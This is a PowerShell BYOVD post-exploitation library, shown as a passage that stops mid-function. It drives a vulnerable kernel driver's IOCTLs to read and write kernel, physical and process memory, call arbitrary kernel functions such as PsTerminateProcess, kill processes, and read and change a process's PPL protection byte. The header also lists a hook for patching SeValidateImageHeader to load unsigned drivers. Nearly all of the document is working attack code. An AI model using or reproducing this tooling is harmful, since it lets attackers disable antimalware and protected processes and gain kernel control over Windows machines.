using namespace System.Management.Automation
using namespace System.Runtime.InteropServices

# Load PPLcontrol.ps1 Libary First Before use
# Or replace helper's Call with your logic

<#
╔═══════════════════════════════════════════════════════════════════╗
║               External Dependencies (PPLcontrol.ps1)              ║
╠═══════════════════════════════════════════════════════════════════╣
║                                                                   ║
║  CORE IOCTL & MEMORY                                              ║
║  ───────────────────                                              ║
║    Invoke-IoctlCall        DeviceIoControl dispatch               ║
║    New-IntPtr              Allocate unmanaged buffer (typed)      ║
║    Free-IntPtr             Free unmanaged memory (Auto|NtHandle)  ║
║                                                                   ║
║  DISPLAY                                                          ║
║  ───────                                                          ║
║    Format-HexView          Hex dump for read operations           ║
║                                                                   ║
║  NATIVE STRINGS                                                   ║
║  ──────────────                                                   ║
║    Init-NativeString       Allocate UNICODE_STRING struct         ║
║    Free-NativeString       Free UNICODE_STRING allocation         ║
║                                                                   ║
║  SYMBOL RESOLUTION                                                ║
║  ─────────────────                                                ║
║    Resolve-SymbolFromFile  Resolve exported RVA from PE on disk   ║
║    Resolve-SymbolFromPdb   Resolve unexported RVA via PDB         ║
║                                                                   ║
║  ERROR HANDLING                                                   ║
║  ──────────────                                                   ║
║    Parse-ErrorMessage      Format NTSTATUS to readable string     ║
║                                                                   ║
║  DRIVER LOADING                                                   ║
║  ──────────────                                                   ║
║    Invoke-SeValidateImageHeaderHook   Patch SeValidateImageHeader ║
║    Get-FileHandle                     Open handle to driver       ║
║    Invoke-Driver                      Alt loader path (Win11)     ║
║                                                                   ║
║  TYPES & CLASSES                                                  ║
║  ───────────────                                                  ║
║    [PE+_IMAGE_DOS_HEADER]             DOS header struct           ║
║    [PE+_IMAGE_NT_HEADERS64]           NT headers struct (x64)     ║
║    [PE+_IMAGE_SECTION_HEADER]         Section header struct       ║
║    $NtApi                             Native API (NtCreateFile)   ║
║                                                                   ║
╚═══════════════════════════════════════════════════════════════════╝
#>

# Demo Code with lot of samples
<#
$psTerminate  = 7373820 # From PDB, Windows 10.0.19044.7846
$ntMod = Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe'
$ntVA  = [Int64]$ntMod.ImageBase

Write-Host ("  [+] ntoskrnl.exe   : VA 0x{0:X16} (Size: 0x{1:X})" -f $ntVA, $ntMod.ImageSize)

# ---------------------------------------------------------------------------
# Driver Map using Invoke, Read, Write
# ---------------------------------------------------------------------------
 
Map-Driver `
    -handle $hFile `
    -DriverPath "D:\Software\MS Tools Pack\Post-Exploitation Tools\BYOVD\AdvCare.sys" `
    -DriverName AdvCare `
    -DeviceName AdvCare `
    -DevicePrefix Device

# ---------------------------------------------------------------------------
# Read first 8 bytes from kernel VA using Read-KernelVaToUserAlloc
# ---------------------------------------------------------------------------

$vaRead = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA $ntVA -Size 8
if ($vaRead.AllocatedUserPtr -ne [IntPtr]::Zero) {
    try {
        $bytesFromVA = New-Object Byte[] 8
        [Marshal]::Copy($vaRead.AllocatedUserPtr, $bytesFromVA, 0, 8)
        $sigVA = [System.Text.Encoding]::ASCII.GetString($bytesFromVA, 0, 2)

        Write-Host ("  [+] VA Read        : Sig '{0}' | Bytes [{1}]" -f $sigVA, ($bytesFromVA -join ', '))
    } finally { }
}

# ---------------------------------------------------------------------------
# Translate kernel VA to physical address and map into user space
# ---------------------------------------------------------------------------

$paInfo = Convert-VirtualToPhysicalAddress -Handle $hFile -VirtualAddress $ntVA
if ($paInfo.PhysicalAddress -ne 0) {
    $mapRes = Map-PhysicalMemoryView `
        -Handle          $hFile `
        -PhysicalAddress ([Int64]$paInfo.PhysicalAddress) `
        -Size            4096

    Write-Host ("  [+] Map PA->UserVA : PA 0x{0:X} -> VA 0x{1:X16} | {2}" -f `
        $paInfo.PhysicalAddress, $mapRes.MappedUserAddress.ToInt64(), $mapRes.Status.NTSTATUS)

    if ($mapRes.MappedUserAddress -ne [IntPtr]::Zero) {
        try {
            $sigMap = [Marshal]::PtrToStringAnsi($mapRes.MappedUserAddress, 2)
            $magic  = [Marshal]::ReadInt16($mapRes.MappedUserAddress)

            Write-Host ("  [+] Mapped View    : Sig '{0}' | Magic 0x{1:X4}" -f $sigMap, $magic)
        }
        finally {
            # 3. Always unmap the user view when finished
            $unmapRes = Unmap-PhysicalMemoryView -Handle $hFile -MappedUserAddress $mapRes.MappedUserAddress
            Write-Host ("  [-] Unmapped View  : {0}" -f $unmapRes.Status.NTSTATUS)
        }
    }
}

# ---------------------------------------------------------------------------
# Resolve EPROCESS and invoke PsTerminateProcess on a test Notepad process
# ---------------------------------------------------------------------------

$ntBase = (Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe').ImageBase
$proc   = Start-Process -FilePath Notepad -WindowStyle Normal -PassThru
$eProc  = (Get-ProcessEprocess -Handle $hFile -ProcessId $proc.Id).EprocessAddress

if ($ntBase -ne 0 -and $eProc -ne 0) {
    $funcVA  = [Int64]$ntBase + [Int64]$psTerminate
    $callRes = Invoke-KernelFunctionAtVa -Handle $hFile -FunctionVA $funcVA -Args @([Int64]$eProc, 0L)
    Write-Host ("  [+] Call VA        : Ret 0x{0:X} | {1}" -f $callRes.ReturnValue, $callRes.Status.NTSTATUS)
}

# ---------------------------------------------------------------------------
# Read Process Memory using API & PA Mapper
# ---------------------------------------------------------------------------

$testVal  = New-IntPtr -Size 8 -InitialValue 8 -ValueType long
$va       = [Int64]$testVal.ToInt64()

# 1. Read via process memory walker
$procBytes = (Read-ProcessMemory -Handle $hFile -ProcessId $PID -TargetAddress $va -Size 8).Bytes
$vaValue   = [System.BitConverter]::ToInt64($procBytes, 0)

# 2. Translate VA -> PA and read physical memory
$paInfo    = Convert-VirtualToPhysicalAddress -Handle $hFile -VirtualAddress $va -ProcessId $PID
$paBytes   = (Read-PhysicalMemory -Handle $hFile -PhysicalAddress ([Int64]$paInfo.PhysicalAddress) -Size 8 -CacheType Cached).Bytes
$paValue   = [System.BitConverter]::ToInt64($paBytes, 0)

# 3. Walk page tables and read value from resolved PA
$ptInfo    = Resolve-PageTableWalk -Handle $hFile -VA64 $va -ProcessID $PID
$ptBytes   = (Read-PhysicalMemory -Handle $hFile -PhysicalAddress ([Int64]$ptInfo.PhysicalAddress) -Size 8 -CacheType Cached).Bytes
$ptValue   = [System.BitConverter]::ToInt64($ptBytes, 0)

Write-Host ("  [+] Read VA / PA   : VA 0x{0:X16} = {1} | PA 0x{2:X} = {3}" -f $va, $vaValue, $paInfo.PhysicalAddress, $paValue)
Write-Host ("  [+] Page Walk      : CR3 0x{0:X} | Page {1} | PA 0x{2:X} = {3}" -f $ptInfo.CR3, $ptInfo.PageSize, $ptInfo.PhysicalAddress, $ptValue)
Write-Host

# ---------------------------------------------------------------------------
# Cpu Msr Test
# ---------------------------------------------------------------------------

function Fmt($val) { '0x' + ([Int64]$val).ToString('X16') }

# Vendor String (leaf 0)
$leaf0 = Invoke-Cpuid -Handle $hFile -FunctionId 0
$maxLeaf = $leaf0.EAX

$vendorBytes = [byte[]]::new(12)
[BitConverter]::GetBytes([Int32]$leaf0.EBX).CopyTo($vendorBytes, 0)
[BitConverter]::GetBytes([Int32]$leaf0.EDX).CopyTo($vendorBytes, 4)
[BitConverter]::GetBytes([Int32]$leaf0.ECX).CopyTo($vendorBytes, 8)
$vendor = [Text.Encoding]::ASCII.GetString($vendorBytes)

# Brand String (leaves 0x80000002..0x80000004)
$brandBytes = [byte[]]::new(48)
for ($i = 0; $i -lt 3; $i++) {
    $leaf = Invoke-Cpuid -Handle $hFile -FunctionId (0x80000002 + $i)
    [BitConverter]::GetBytes([Int32]$leaf.EAX).CopyTo($brandBytes, $i * 16 + 0)
    [BitConverter]::GetBytes([Int32]$leaf.EBX).CopyTo($brandBytes, $i * 16 + 4)
    [BitConverter]::GetBytes([Int32]$leaf.ECX).CopyTo($brandBytes, $i * 16 + 8)
    [BitConverter]::GetBytes([Int32]$leaf.EDX).CopyTo($brandBytes, $i * 16 + 12)
}
$brand = [Text.Encoding]::ASCII.GetString($brandBytes).Trim("`0").Trim()

# Signature (leaf 1) — Family / Model / Stepping
$leaf1   = Invoke-Cpuid -Handle $hFile -FunctionId 1
$eax     = [Int32]$leaf1.EAX
$stepping = $eax -band 0xF
$baseModel  = ($eax -shr 4) -band 0xF
$baseFamily = ($eax -shr 8) -band 0xF
$extModel   = ($eax -shr 16) -band 0xF
$extFamily  = ($eax -shr 20) -band 0xFF

$family = if ($baseFamily -eq 0xF) { $baseFamily + $extFamily } else { $baseFamily }
$model  = if ($baseFamily -in @(0x6, 0xF)) { ($extModel -shl 4) + $baseModel } else { $baseModel }

# Feature Flags (leaf 1)
$edx = [Int32]$leaf1.EDX
$ecx = [Int32]$leaf1.ECX
$features = @()
if ($edx -band (1 -shl 25)) { $features += 'SSE' }
if ($edx -band (1 -shl 26)) { $features += 'SSE2' }
if ($ecx -band (1 -shl  0)) { $features += 'SSE3' }
if ($ecx -band (1 -shl  9)) { $features += 'SSSE3' }
if ($ecx -band (1 -shl 19)) { $features += 'SSE4.1' }
if ($ecx -band (1 -shl 20)) { $features += 'SSE4.2' }
if ($ecx -band (1 -shl 28)) { $features += 'AVX' }
if ($ecx -band (1 -shl 25)) { $features += 'AES-NI' }
if ($ecx -band (1 -shl  5)) { $features += 'VMX' }
if ($edx -band (1 -shl  4)) { $features += 'TSC' }
if ($edx -band (1 -shl 23)) { $features += 'MMX' }

# Extended Features (leaf 7, sub-leaf 0)
$leaf7 = Invoke-Cpuid -Handle $hFile -FunctionId 7 -SubFunctionId 0
$ebx7  = [Int32]$leaf7.EBX
if ($ebx7 -band (1 -shl  5)) { $features += 'AVX2' }
if ($ebx7 -band (1 -shl 16)) { $features += 'AVX-512F' }

# Core / Thread Count (leaf 1)
$logicalPerPkg = ($leaf1.EBX -shr 16) -band 0xFF


# Print
Write-Host
Write-Host "  [+] CPU Vendor     : $vendor"
Write-Host "  [+] CPU Brand      : $brand"
Write-Host "  [+] Family/Model   : Family $family, Model $model, Stepping $stepping"
Write-Host "  [+] Max CPUID Leaf : 0x$($maxLeaf.ToString('X'))"
Write-Host "  [+] Logical CPUs   : $logicalPerPkg (per package)"
Write-Host "  [+] Features       : $($features -join ', ')"
Write-Host

Write-Host "`n=== CPU System Table MSRs ===" -ForegroundColor Cyan

$lstar = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000082
Write-Host "[+] LSTAR (SYSCALL RIP)    : $(Fmt $lstar.Value)"

$star  = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000081
Write-Host "[+] STAR  (SYSCALL CS/SS)  : $(Fmt $star.Value)"

$cstar = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000083
Write-Host "[+] CSTAR (SYSCALL32 RIP)  : $(Fmt $cstar.Value)"

$sfmask = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000084
Write-Host "[+] FMASK (SYSCALL RFLAGS) : $(Fmt $sfmask.Value)"

$gsBase  = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000101
Write-Host "`n[+] GS_BASE (kernel KPCR)  : $(Fmt $gsBase.Value)"

$kgsBase = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000102
Write-Host "[+] KERNEL_GS_BASE (swap)  : $(Fmt $kgsBase.Value)"

$fsBase  = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000100
Write-Host "[+] FS_BASE                : $(Fmt $fsBase.Value)"

$sysCs  = Read-CpuMsr -Handle $hFile -MsrIndex 0x174
$sysEsp = Read-CpuMsr -Handle $hFile -MsrIndex 0x175
$sysEip = Read-CpuMsr -Handle $hFile -MsrIndex 0x176
Write-Host "`n[+] SYSENTER_CS            : $(Fmt $sysCs.Value)"
Write-Host "[+] SYSENTER_ESP           : $(Fmt $sysEsp.Value)"
Write-Host "[+] SYSENTER_EIP           : $(Fmt $sysEip.Value)"

$efer = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000080
Write-Host "`n[+] EFER                   : $(Fmt $efer.Value)"
Write-Host "    SYSCALL (SCE)          : $($efer.Value -band 1)"
Write-Host "    Long Mode (LME)        : $(($efer.Value -shr 8) -band 1)"
Write-Host "    Long Mode Active       : $(($efer.Value -shr 10) -band 1)"
Write-Host "    NX Enable              : $(($efer.Value -shr 11) -band 1)"

# 1. Get KPCR from GS_BASE
$gs = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000101
Write-Host "[+] KPCR (GS_BASE): $(Fmt $gs.Value)"

# 2. Read IdtBase from KPCR+0x38
$idtResult = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA ([IntPtr]::Add($gs.Value, 0x38)) -Size 8
$idtBase = [Int64][Marshal]::ReadInt64($idtResult.AllocatedUserPtr, 0)
Write-Host "[+] IDT Base      : $(Fmt $idtBase)`n"

# 3. Also read GDT and TSS while we're here
$gdtResult = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA ([IntPtr]::Add($gs.Value, 0x40)) -Size 8
$gdtBase = [Int64][Marshal]::ReadInt64($gdtResult.AllocatedUserPtr, 0)
Write-Host "[+] GDT Base      : $(Fmt $gdtBase)"

$tssResult = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA ([IntPtr]::Add($gs.Value, 0x48)) -Size 8
$tssBase = [Int64][Marshal]::ReadInt64($tssResult.AllocatedUserPtr, 0)
Write-Host "[+] TSS Base      : $(Fmt $tssBase)`n"

# 4. Parse IDT entries (each = 16 bytes)
$names = @{
    0x00 = '#DE Divide Error'
    0x01 = '#DB Debug'
    0x02 = 'NMI'
    0x03 = '#BP Breakpoint'
    0x04 = '#OF Overflow'
    0x05 = '#BR Bound Range'
    0x06 = '#UD Invalid Opcode'
    0x07 = '#NM Device N/A'
    0x08 = '#DF Double Fault'
    0x0A = '#TS Invalid TSS'
    0x0B = '#NP Segment Not Present'
    0x0C = '#SS Stack Fault'
    0x0D = '#GP General Protection'
    0x0E = '#PF Page Fault'
    0x12 = '#MC Machine Check'
    0x2C = 'Assertion'
    0x2F = 'Spurious Int'
}

# Read first 48 IDT entries (48 * 16 = 768 bytes)
$count = 48
$idtData = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA $idtBase -Size ($count * 16)

Write-Host "=== IDT Entries ===" -ForegroundColor Cyan
Write-Host ("{0,-6} {1,-28} {2,-20} {3}" -f "Vec", "Name", "Handler", "IST")
Write-Host ("-" * 70)

for ($i = 0; $i -lt $count; $i++) {
    $off = $i * 16
    $lo   = [Int32][Marshal]::ReadInt16($idtData.AllocatedUserPtr, $off) -band 0xFFFF
    $sel  = [Int32][Marshal]::ReadInt16($idtData.AllocatedUserPtr, $off + 2) -band 0xFFFF
    $ist  = [Marshal]::ReadByte($idtData.AllocatedUserPtr, $off + 4) -band 0x7
    $mid  = [Int32][Marshal]::ReadInt16($idtData.AllocatedUserPtr, $off + 6) -band 0xFFFF
    $hi   = [Int64][Int32][Marshal]::ReadInt32($idtData.AllocatedUserPtr, $off + 8)

    $handler = ($hi -shl 32) -bor ($mid -shl 16) -bor $lo

    $name = if ($names.ContainsKey($i)) { $names[$i] } else { "-" }

    if ($handler -ne 0) {
        $istStr = if ($ist -gt 0) { "IST$ist" } else { "-" }
        Write-Host ("{0,-6} {1,-28} {2,-20} {3}" -f "0x$($i.ToString('X2'))", $name, (Fmt $handler), $istStr)
    }
}

foreach ($ptr in @($idtResult, $gdtResult, $tssResult, $idtData)) {
    if ($ptr -and $ptr.AllocatedUserPtr -ne [IntPtr]::Zero) {
        Free-IntPtr $ptr.AllocatedUserPtr -Method NtHandle
    }
}
#>

#region Misc
function Assert-KernelHandle {
    param([Parameter(Mandatory)][IntPtr]$Handle)
    if ($Handle -eq [IntPtr]::Zero) {
        throw "Invalid KernelHelper handle (IntPtr.Zero)."
    }
}
#endregion
#region Helpers
# IOCTL_GET_KERNEL_MODULE (0x80C -> 0x222030) | Size: 272 bytes
function Get-KernelModuleInfo {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [string]$ModuleName = "ntoskrnl.exe"
    )
    Assert-KernelHandle $Handle

    $inOutPtr = New-IntPtr -Size 272
    try {
        if (-not [string]::IsNullOrEmpty($ModuleName)) {
            $nameBytes = [System.Text.Encoding]::ASCII.GetBytes($ModuleName)
            $copyLen   = [Math]::Min($nameBytes.Length, 255)
            [Marshal]::Copy($nameBytes, 0, $inOutPtr, $copyLen)
        }

        $status = Invoke-IoctlCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222030 -InOutPtr $inOutPtr -InputSize 272 -OutputSize 272
        [PSCustomObject]@{
            ModuleName = $ModuleName
            ImageBase  = [Int64][Marshal]::ReadInt64($inOutPtr, 256)
            ImageSize  = [Int32][Marshal]::ReadInt32($inOutPtr, 264)
            Status     = $status
        }
    }
    finally {
        Free-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_VA_TO_PA (0x809 -> 0x222024) | Size: 24 bytes
function Convert-VirtualToPhysicalAddress {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$VirtualAddress,
        [Int32]$ProcessId = 0,
        [Int32]$LockPage = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = New-IntPtr -Size 24 -TypeSize ([Int32], [Int32], [Int64], [Int64]) -Values ($ProcessId, $LockPage, $VirtualAddress, 0)
    try {
        $status = Invoke-IoctlCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222024 -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24
        $pa     = [Int64][Marshal]::ReadInt64($inOutPtr, 16)

        [PSCustomObject]@{
            ProcessId       = $ProcessId
            LockPage        = $LockPage
            VirtualAddress  = $VirtualAddress
            PhysicalAddress = $pa
            Status          = $status
        }
    }
    finally {
        Free-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_CALL_KERNEL_VA (0x80D -> 0x222034) | Size: 120 bytes
function Invoke-KernelFunctionAtVa {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$FunctionVA,
        [Int64[]]$Args = @()
    )
    Assert-KernelHandle $Handle
    if ($FunctionVA -eq 0) { throw "FunctionVA cannot be 0." }
    if ($Args.Count -gt 12) { throw "IOCTL_CALL_KERNEL_VA supports at most 12 arguments (received $($Args.Count))." }

    $argCount = if ($Args) { [Int32]$Args.Count } else { 0 }
    $inOutPtr = New-IntPtr -Size 120

    try {
        [Marshal]::WriteInt64($inOutPtr, 0,  $FunctionVA)
        [Marshal]::WriteInt32($inOutPtr, 8,  $argCount)
        [Marshal]::WriteInt32($inOutPtr, 12, 0)

        for ($i = 0; $i -lt 12; $i++) {
            $val = if ($i -lt $argCount) { [Int64]$Args[$i] } else { [Int64]0 }
            [Marshal]::WriteInt64($inOutPtr, 16 + ($i * 8), $val)
        }

        $status  = Invoke-IoctlCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222034 -InOutPtr $inOutPtr -InputSize 120 -OutputSize 120
        $callRet = [Int64][Marshal]::ReadInt64($inOutPtr, 112)

        [PSCustomObject]@{
            FunctionVA  = $FunctionVA
            ArgCount    = $argCount
            Args        = $Args
            ReturnValue = $callRet
            Status      = $status
        }
    }
    finally {
        Free-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_WALK_PAGE_TABLES (0x80F -> 0x22203C) | Size: 80 bytes
function Resolve-PageTableWalk {
    [CmdletBinding(DefaultParameterSetName = 'Int64')]
    param(
        [Parameter(Mandatory = $true)]
        [IntPtr]$Handle,

        [Parameter(Mandatory = $true, ParameterSetName = 'Default', Position = 0)]
        [Int64]$VA = 0,

        [Parameter(Mandatory = $true, ParameterSetName = 'Int32', Position = 0)]
        [Int32]$VA32 = 0,

        [Parameter(Mandatory = $true, ParameterSetName = 'Int64', Position = 0)]
        [Int64]$VA64 = 0,

        [Parameter(Mandatory = $true, ParameterSetName = 'IntPtr', Position = 0)]
        [IntPtr]$VAPtr = 0,

        [Parameter(Mandatory = $false, Position = 1)]
        [ValidateRange(0, [Int32]::MaxValue)]
        [Int32]$ProcessID = 4
    )

    Assert-KernelHandle $Handle

    switch ($PSCmdlet.ParameterSetName) {
        'Int32'  { $VA = [Int64]([Int32]$VA32) }
        'Int64'  { $VA = [BitConverter]::ToInt64([BitConverter]::GetBytes([Int64]$VA64), 0) }
        'IntPtr' { $VA = [BitConverter]::ToInt64([BitConverter]::GetBytes([Int64]$VAPtr), 0) }
    }

    $vaInt64  = [BitConverter]::ToInt64([BitConverter]::GetBytes($VA), 0)
    $inOutPtr = New-IntPtr -Size 80
    try {
        [Marshal]::WriteInt32($inOutPtr, 0, $ProcessID)
        [Marshal]::WriteInt64($inOutPtr, 8, $vaInt64)

        $status = Invoke-IoctlCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22203C -InOutPtr $inOutPtr -InputSize 80 -OutputSize 80

        $pageSizeBytes = [Marshal]::ReadInt32($inOutPtr, 4)
        $failedCode    = [Marshal]::ReadInt32($inOutPtr, 72)

        $pageLabel = switch ($pageSizeBytes) {
            0x1000     { "4KB" }
            0x200000   { "2MB" }
            0x40000000 { "1GB" }
            default    { "Unmapped" }
        }

        $failedLabel = switch ($failedCode) {
            1 { "PML4 (Present=0)" }
            2 { "PDPT (Present=0)" }
            3 { "PD (Present=0)" }
            4 { "PT (Present=0)" }
            default { $null }
        }

        [PSCustomObject]@{
            ProcessId       = $ProcessID
            Eprocess        = [Marshal]::ReadInt64($inOutPtr, 16)
            CR3             = [Marshal]::ReadInt64($inOutPtr, 24)
            VirtualAddress  = $VA
            PML4E           = [Marshal]::ReadInt64($inOutPtr, 32)
            PDPTE           = [Marshal]::ReadInt64($inOutPtr, 40)
            PDE             = [Marshal]::ReadInt64($inOutPtr, 48)
            PTE             = [Marshal]::ReadInt64($inOutPtr, 56)
            PageSize        = $pageLabel
            PhysicalAddress = [Marshal]::ReadInt64($inOutPtr, 64)
            FailedLevel     = $failedLabel
            Status          = $status
        }
    }
    finally {
        Free-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_CPUID (0x817 -> 0x22205C) | Size: 24 bytes
function Invoke-Cpuid {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$FunctionId,
        [Int32]$SubFunctionId = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = New-IntPtr -Size 24
    try {
        [Marshal]::WriteInt32($inOutPtr, 0, $FunctionId)
        [Marshal]::WriteInt32($inOutPtr, 4, $SubFunctionId)

        $status = Invoke-IoctlCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22205C -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24

        [PSCustomObject]@{
            FunctionId    = $FunctionId
            SubFunctionId = $SubFunctionId
            EAX           = [Int32][Marshal]::ReadInt32($inOutPtr, 8)
            EBX           = [Int32][Marshal]::ReadInt32($inOutPtr, 12)
            ECX           = [Int32][Marshal]::ReadInt32($inOutPtr, 16)
            EDX           = [Int32][Marshal]::ReadInt32($inOutPtr, 20)
            Status        = $status
        }
    }
    finally {
        Free-IntPtr $inOutPtr -Method Auto
    }
}
#endregion
#region Process
# IOCTL_READ_PROCESS_MEM (0x806 -> 0x222018)  | Size: 40 bytes
# IOCTL_WRITE_PROCESS_MEM (0x814 -> 0x222050) | Size: 40 bytes
function Read-ProcessMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Parameter(Mandatory)][Int64]$TargetAddress,
        [Int64]$Size = 64,
        [switch]$HexView
    )
    Assert-KernelHandle $Handle

    $localRecvBuf = New-IntPtr -Size $Size
    $inOutPtr     = New-IntPtr -Size 40 -TypeSize ([Int32], [Int32], [Int64], [Int64], [Int64], [Int64]) -Values (
        $ProcessId,
        0,
        $TargetAddress,
        [Int64]$localRecvBuf.ToInt64(),
        $Size,
        0
    )
    try {
        $status    = Invoke-IoctlCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222018 -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesRead = [Int64][Marshal]::ReadInt64($inOutPtr, 32)
        $copied    = @()

        if ($bytesRead -gt 0) {
            $len = [Int32][Math]::Min($bytesRead, $Size)
            $copied = New-Object Byte[] $len
            [Marshal]::Copy($localRecvBuf, $copied, 0, $len)
            if ($HexView) {
                Format-HexView -Address $localRecvBuf -Size $len -Mode 16x
            }
        }

        [PSCustomObject]@{
            ProcessId     = $ProcessId
            TargetAddress = $TargetAddress
            BytesRead     = $bytesRead
            Bytes         = $copied
            Status        = $status
        }
    }
    finally {
        Free-IntPtr $localRecvBuf -Method Auto
        Free-IntPtr $inOutPtr -Method Auto
    }
}
function Write-ProcessMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Parameter(Mandatory)][Int64]$TargetAddress,
        [Parameter(Mandatory)][Byte[]]$Bytes
    )
    Assert-KernelHandle $Handle
    if ($Bytes.Length -eq 0) { throw "Bytes array cannot be empty." }

    $srcBuf   = New-IntPtr -Size $Bytes.Length
    $inOutPtr = New-IntPtr -Size 40 -TypeSize ([Int32], [Int32], [Int64], [Int64], [Int64], [Int64]) -Values (
        $ProcessId,
        0,
        $TargetAddress,
        [Int64]$srcBuf.ToInt64(),
        [Int64]$Bytes.Length,
        0
    )
    try {
        [Marshal]::Copy($Bytes, 0, $srcBuf, $Bytes.Length)
        $status       = Invoke-IoctlCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222050 -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesWritten = [Int64][Marshal]::ReadInt64($inOutPtr, 32)

        [PSCustomObject]@{
            ProcessId    = $ProcessId
            TargetAddress = $TargetAddress
            BytesWritten = $bytesWritten
            Status       = $status
        }
    }
    finally {
        Free-IntPtr $srcBuf -Method Auto
        Free-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_TERMINATE_PROCESS (0x805 -> 0x222014) | Size: 8 bytes
function Stop-TargetProcess {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Int32]$ExitStatus = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = New-IntPtr -Size 8 -TypeSize ([Int32], [Int32]) -Values ($ProcessId, $ExitStatus)
    try {
        $status = Invoke-IoctlCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222014 -InOutPtr $inOutPtr -InputSize 8 -OutputSize 0
        [PSCustomObject]@{
            ProcessId  = $ProcessId
            ExitStatus = $ExitStatus
            Status     = $status
        }
    }
    finally {
        Free-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_GET_EPROCESS (0x80E -> 0x222038) | Size: 16 bytes
function Get-ProcessEprocess {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId
    )
    Assert-KernelHandle $Handle

    $inOutPtr = New-IntPtr -Size 16 -TypeSize ([Int32], [Int32], [Int64]) -Values ($ProcessId, 0, 0)
    try {
        $status   = Invoke-IoctlCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222038 -InOutPtr $inOutPtr -InputSize 16 -OutputSize 16
        $eprocess = [Int64][Marshal]::ReadInt64($inOutPtr, 8)

        [PSCustomObject]@{
            ProcessId       = $ProcessId
            EprocessAddress = $eprocess
            Status          = $status
        }
    }
    finally {
        Free-IntPtr $inOutPtr -Method Auto
    }
}

$script:PsProtectionOffset = 0
function Find-PsProtectionOffset {
    $build = [int](Get-CimInstance Win32_OperatingSystem).BuildNumber
    $script:PsProtectionOffset = switch ($true) {
        ($build -ge 26100) { 0x5FA; break }
        ($build -ge 19041) { 0x87A; break }
        ($build -ge 18362) { 0x6FA; break }
        ($build -ge 17134) { 0x6CA; break }
        ($build -ge 14393) { 0x6C2; break }
        ($build -ge 10240) { 0x6AA; break }
        default            { 0x87A }
    }
}
function Get-ProcessProtection {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId
    )
    Assert-KernelHandle $Handle

    if ($script:PsProtectionOffset -eq 0) { Find-PsProtectionOffset }

    $eproc = Get-ProcessEprocess -Handle $Handle -ProcessId $ProcessId
    if (-not $eproc.Status.Success) { throw "Failed to get EPROCESS for PID $ProcessId : 0x$($eproc.Status.NTSTATUS)" }

    $protAddr = [Int64]$eproc.EprocessAddress + $script:PsProtectionOffset

    $readResult = Read-KernelVaToUserAlloc -Handle $Handle -TargetVA $protAddr -Size 1
    if (-not $readResult.Status.Success) { throw "Failed to read PS_PROTECTION: 0x$($readResult.Status.NTSTATUS)" }

    $protByte = 0
    try { $protByte = [Marshal]::ReadByte([IntPtr]$readResult.AllocatedUserPtr) }
    finally { Free-IntPtr ([IntPtr]$readResult.AllocatedUserPtr) -Method NtHandle }

    $signerInt = ($protByte -shr 4) -band 0x0F
    $typeInt   = $protByte -band 0x0F

    $signerNames = @('None','Authenticode','CodeGen','Antimalware','Lsa','Windows','WinTcb','WinSystem','App')
    $typeNames   = @('None','PPL','PP')

    [PSCustomObject]@{
        ProcessId        = $ProcessId
        EprocessAddress  = '0x{0:X16}' -f ([Int64]$eproc.EprocessAddress)
        ProtectionOffset = '0x{0:X}' -f $script:PsProtectionOffset
        ProtectionByte   = '0x{0:X2}' -f $protByte
        Signer           = if ($signerInt -lt $signerNames.Count) { $signerNames[$signerInt] } else { "Unknown ($signerInt)" }
        Type             = if ($typeInt -lt $typeNames.Count) { $typeNames[$typeInt] } else { "Unknown ($typeInt)" }
        SignerValue      = $signerInt
        TypeValue        = $typeInt
    }
}

function Set-ProcessProtection {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
